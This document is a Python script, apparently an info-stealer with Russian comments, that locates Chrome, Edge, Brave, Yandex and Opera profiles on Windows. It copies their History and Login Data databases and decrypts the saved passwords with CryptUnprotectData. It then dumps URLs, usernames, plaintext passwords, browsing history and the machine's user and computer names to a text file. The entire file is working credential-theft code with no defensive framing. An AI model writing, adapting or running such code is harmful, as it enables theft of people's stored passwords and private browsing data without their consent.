import os
import sqlite3
import shutil
import time
from datetime import datetime, timedelta
import win32crypt
import tempfile

OUTPUT_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "dump_pc")
OUTPUT_FILE = os.path.join(OUTPUT_DIR, "dump.txt")

CHROMIUM_BROWSERS = {
    "Google Chrome": os.path.join(os.environ['LOCALAPPDATA'], 'Google', 'Chrome', 'User Data'),
    "Microsoft Edge": os.path.join(os.environ['LOCALAPPDATA'], 'Microsoft', 'Edge', 'User Data'),
    "Brave": os.path.join(os.environ['LOCALAPPDATA'], 'BraveSoftware', 'Brave-Browser', 'User Data'),
    "Yandex": os.path.join(os.environ['LOCALAPPDATA'], 'Yandex', 'YandexBrowser', 'User Data'),
    "Opera": os.path.join(os.environ['APPDATA'], 'Opera Software', 'Opera Stable')
}

def ensure_output_dir():
    if not os.path.exists(OUTPUT_DIR):
        os.makedirs(OUTPUT_DIR)

def write_to_file(text):
    with open(OUTPUT_FILE, 'a', encoding='utf-8') as f:
        f.write(text)

def convert_chrometime(chrometime):
    try:
        if chrometime and chrometime > 0:
            epoch_start = datetime(1601, 1, 1)
            delta = timedelta(microseconds=chrometime)
            return (epoch_start + delta).strftime('%Y-%m-%d %H:%M:%S')
    except:
        pass
    return "N/A"

def copy_sqlite_db(src_path):
    if not os.path.exists(src_path):
        return None
    try:
        temp_dir = tempfile.gettempdir()
        temp_db_path = os.path.join(temp_dir, f"temp_{int(time.time())}.db")
        shutil.copy2(src_path, temp_db_path)
        return temp_db_path
    except:
        return None

def get_browser_history(profile_path, browser_name):
    history_data = []
    history_db_path = os.path.join(profile_path, 'Default', 'History')
    
    if browser_name == "Opera" and not os.path.exists(history_db_path):
        history_db_path = os.path.join(profile_path, 'History')

    if not os.path.exists(history_db_path):
        return history_data

    temp_db = copy_sqlite_db(history_db_path)
    if not temp_db:
        return history_data

    try:
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC")
        rows = cursor.fetchall()
        for row in rows:
            history_data.append({
                'url': row[0],
                'title': row[1],
                'visit_count': row[2],
                'last_visit': convert_chrometime(row[3])
            })
        conn.close()
    except:
        pass
    finally:
        try:
            os.remove(temp_db)
        except:
            pass
    return history_data

def get_browser_passwords(profile_path, browser_name):
    password_data = []
    login_db_path = os.path.join(profile_path, 'Default', 'Login Data')
    
    if browser_name == "Opera" and not os.path.exists(login_db_path):
        login_db_path = os.path.join(profile_path, 'Login Data')

    if not os.path.exists(login_db_path):
        return password_data

    temp_db = copy_sqlite_db(login_db_path)
    if not temp_db:
        return password_data

    try:
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT origin_url, username_value, password_value, date_created FROM logins")
        rows = cursor.fetchall()
        for row in rows:
            encrypted_password = row[2]
            decrypted_password = ""
            if encrypted_password:
                try:
                    decrypted_password = win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode('utf-8')
                except:
                    decrypted_password = "[DECRYPT ERROR]"
            
            password_data.append({
                'url': row[0],
                'username': row[1],
                'password': decrypted_password,
                'created': convert_chrometime(row[3])
            })
        conn.close()
    except:
        pass
    finally:
        try:
            os.remove(temp_db)
        except:
            pass
    return password_data

def save_browser_data(browser_name, history, passwords):
    write_to_file(f"\n\n{'='*60}\n")
    write_to_file(f"[BROWSER: {browser_name}]\n")
    write_to_file(f"{'='*60}\n")
    
    # История
    write_to_file(f"\n[SECTION: HISTORY]\n{'-'*40}\n")
    if history:
        for entry in history:
            write_to_file(f"Time: {entry['last_visit']}\n")
            write_to_file(f"URL: {entry['url']}\n")
            write_to_file(f"Title: {entry['title']}\n")
            write_to_file(f"Visits: {entry['visit_count']}\n")
            write_to_file(f"{'-'*30}\n")
    else:
        write_to_file("[NO HISTORY FOUND]\n")
    
    # Пароли
    write_to_file(f"\n[SECTION: PASSWORDS]\n{'-'*40}\n")
    if passwords:
        for entry in passwords:
            write_to_file(f"URL: {entry['url']}\n")
            write_to_file(f"Username: {entry['username']}\n")
            write_to_file(f"Password: {entry['password']}\n")
            write_to_file(f"Created: {entry['created']}\n")
            write_to_file(f"{'-'*30}\n")
    else:
        write_to_file("[NO PASSWORDS FOUND]\n")

def main():
    print("[*] Windows Data Collector (Unified Output)")
    ensure_output_dir()
    
    # Очистка/создание файла
    with open(OUTPUT_FILE, 'w', encoding='utf-8') as f:
        f.write(f"=== WINDOWS DATA DUMP ===\n")
        f.write(f"Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"User: {os.environ.get('USERNAME', 'UNKNOWN')}\n")
        f.write(f"Computer: {os.environ.get('COMPUTERNAME', 'UNKNOWN')}\n")
    
    for browser_name, profile_path in CHROMIUM_BROWSERS.items():
        print(f"[*] Processing: {browser_name}")
        if not os.path.exists(profile_path):
            write_to_file(f"\n[!] {browser_name}: Profile not found at {profile_path}\n")
            continue
        
        history = get_browser_history(profile_path, browser_name)
        passwords = get_browser_passwords(profile_path, browser_name)
        save_browser_data(browser_name, history, passwords)
    
    print(f"\n[+] All data saved to: {OUTPUT_FILE}")

if __name__ == "__main__":
    main()